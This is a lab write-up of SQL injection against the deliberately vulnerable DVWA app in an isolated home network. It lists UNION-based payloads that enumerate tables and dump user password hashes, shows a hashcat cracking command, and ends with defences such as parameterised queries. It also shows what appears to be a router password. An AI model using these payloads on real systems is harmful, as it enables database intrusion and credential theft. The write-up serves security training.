# DVWA Lab — SQL Injection (Low Security)

**Lab Environment**
- Attacker: Kali Linux on ThinkPad T14s — `192.168.10.148`
- Target: Ubuntu Server 24.04 on MacBook Air 2015 — `192.168.10.145`
- Network: Isolated lab network via rooted DJA0231 router (`H0mL@b`)
- DVWA Security Level: Low

---

## What is SQL Injection?

SQL Injection (SQLi) is a web security vulnerability where an attacker manipulates the SQL queries an application sends to its database. When user input is not properly sanitised before being included in a query, an attacker can inject their own SQL code — reading data they shouldn't have access to, bypassing authentication, or in some cases executing commands on the underlying server.

It consistently ranks in the **OWASP Top 10** most critical web application security risks.

---

## Attack Chain

### Step 1 — Confirm Injection Point

**Payload:**
```
1'
```

**What happens:**
The single quote breaks the SQL syntax. The database receives a malformed query and throws an error — confirming that input is being passed directly into the query without sanitisation.

**Query the app runs:**
```sql
SELECT first_name, last_name FROM users WHERE id = '1'';
```

**Result:** PHP error with verbose output — injection confirmed.

---

### Step 2 — Dump All Rows

**Payload:**
```
1' OR '1'='1
```

**What happens:**
The condition `'1'='1'` is always true, so the WHERE clause matches every row in the table.

**Query the app runs:**
```sql
SELECT first_name, last_name FROM users WHERE id = '1' OR '1'='1';
```

**Result:** All 5 users returned — admin, Gordon Brown, Hack Me, Pablo Picasso, Bob Smith.

---

### Step 3 — Determine Column Count

**Payloads:**
```
1' ORDER BY 1#
1' ORDER BY 2#
1' ORDER BY 3#
```

**What happens:**
`ORDER BY` sorts results by column number. When the number exceeds the actual column count, the database errors. `ORDER BY 3` errored — meaning the query returns exactly **2 columns**.

The `#` character comments out the rest of the original query so it doesn't interfere.

---

### Step 4 — Confirm UNION Injection

**Payload:**
```
1' UNION SELECT null, database()#
```

**Query the app runs:**
```sql
SELECT first_name, last_name FROM users WHERE id = '1'
UNION
SELECT null, database();
```

**What happens:**
`UNION` appends a second SELECT to the original. `database()` is a MySQL function that returns the current database name. It appeared in the Surname field, confirming our injected query is executing.

**Result:** `dvwa`

---

### Step 5 — Enumerate Tables

**Payload:**
```
1' UNION SELECT null, table_name FROM information_schema.tables WHERE table_schema='dvwa'#
```

**What happens:**
`information_schema` is a built-in MySQL database containing metadata about all databases, tables, and columns on the server. We query it to map the target database structure.

**Result:**
```
security_log
access_log
guestbook
users
```

---

### Step 6 — Enumerate Columns

**Payload:**
```
1' UNION SELECT null, column_name FROM information_schema.columns WHERE table_name='users'#
```

**What happens:**
Same approach — query `information_schema` for column names inside the `users` table.

**Result:**
```
user_id, first_name, last_name, user, password,
avatar, last_login, failed_login, role, account_enabled
```

---

### Step 7 — Dump Credentials

**Payload:**
```
1' UNION SELECT user, password FROM users#
```

**Query the app runs:**
```sql
SELECT first_name, last_name FROM users WHERE id = '1'
UNION
SELECT user, password FROM users;
```

**Result:**
```
admin     : 1f68038b680015326524d5bbcccbe871
gordonb   : e99a18c428cb38d5f260853678922e03
1337      : 8d3533d75ae2c3966d7e0d4fcc69216b
pablo     : 0d107d09f5bbe40cade3de5c71e9e9b7
smithy    : 5f4dcc3b5aa765d61d8327deb882cf99
```

---

### Step 8 — Crack Password Hashes

The passwords are stored as **MD5 hashes** — a fast, weak hashing algorithm not suitable for password storage.

**Save hashes to file:**
```bash
echo "1f68038b680015326524d5bbcccbe871
e99a18c428cb38d5f260853678922e03
8d3533d75ae2c3966d7e0d4fcc69216b
0d107d09f5bbe40cade3de5c71e9e9b7
5f4dcc3b5aa765d61d8327deb882cf99" > dvwa_hashes.txt
```

**Crack with Hashcat:**
```bash
hashcat -m 0 dvwa_hashes.txt /usr/share/wordlists/rockyou.txt
```

`-m 0` = MD5 mode. Hashcat runs each word from rockyou.txt through the MD5 algorithm and compares the output to the stored hashes until it finds a match.

---

## Key Concepts

| Concept | Explanation |
|---|---|
| SQL Injection | Injecting SQL code through unsanitised user input |
| UNION attack | Appending a second query to extract data from other tables |
| information_schema | MySQL's built-in metadata database — maps all tables and columns |
| MD5 | A fast but broken hashing algorithm — trivially crackable with GPU |
| `#` comment | Comments out the rest of the original query in MySQL |
| `--` comment | Alternative MySQL comment — sometimes requires a trailing space |

---

## Real World SQL Injection Incidents

### 1. Heartland Payment Systems (2008)
One of the largest data breaches in history. Attackers used SQL injection to compromise Heartland's payment processing network, stealing details of approximately **130 million credit and debit cards**. The attacker, Albert Gonzalez, was sentenced to 20 years in prison. The breach cost Heartland over **$140 million** in settlements and fines.

### 2. Sony Pictures (2011)
The hacker group LulzSec breached Sony Pictures using a basic SQL injection attack, dumping the personal information of over **1 million users** including passwords, email addresses, and home addresses. LulzSec described the attack as embarrassingly simple — Sony had no input sanitisation on their login form. Sony's stock dropped and the company faced multiple lawsuits.

### 3. Yahoo Voices (2012)
A group called D33Ds Company used a UNION-based SQL injection attack — exactly the same technique used in this lab — to dump **450,000 plaintext credentials** from Yahoo Voices. The credentials were published publicly. Yahoo had been storing passwords in plaintext with no hashing at all.

### 4. TalkTalk (2015)
A 15-year-old attacker used SQL injection to breach UK telecoms provider TalkTalk, stealing personal and banking data of approximately **157,000 customers**. TalkTalk was fined £400,000 by the ICO — the maximum at the time. The CEO admitted the company had not kept its database software patched or up to date.

### 5. British Airways (2018)
While primarily a Magecart card skimming attack, the initial foothold involved exploiting web application vulnerabilities including injection flaws. Personal and payment details of approximately **500,000 customers** were stolen. BA was fined £20 million under GDPR — reduced from an initial proposed fine of £183 million.

---

## Defences Against SQL Injection

Understanding attacks means understanding the fixes. In a real engagement you'd include these in your report recommendations.

**Parameterised Queries (Prepared Statements)** — The right fix. Input is never concatenated into the query. The database treats it as data only, never as SQL code.

```php
// Vulnerable
$query = "SELECT * FROM users WHERE id = '$id'";

// Safe — parameterised
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$id]);
```

**Input Validation** — Reject anything that doesn't match expected format. A User ID field should only accept integers.

**Least Privilege** — The database user the app connects with should only have the permissions it actually needs. A read-only app user can't DROP tables even if injected.

**Web Application Firewall (WAF)** — Detects and blocks common injection patterns. Not a substitute for fixing the code but adds a layer.

**Error Handling** — Never expose raw database errors to the user. Log them server-side only. Verbose errors give attackers a roadmap.

**Password Hashing** — Use bcrypt, Argon2, or scrypt — not MD5 or SHA1. Slow hashing algorithms make cracking impractical even if hashes are stolen.

---

## Next Steps

- [ ] SQL Injection — Medium security (bypassing basic filters)
- [ ] SQL Injection — High security (bypassing stricter controls)
- [ ] SQL Injection (Blind) — extracting data without visible output
- [ ] Automate with `sqlmap`

---

*Lab conducted in an isolated home lab environment on systems owned and controlled by the author. All activity is legal and for educational purposes only.*
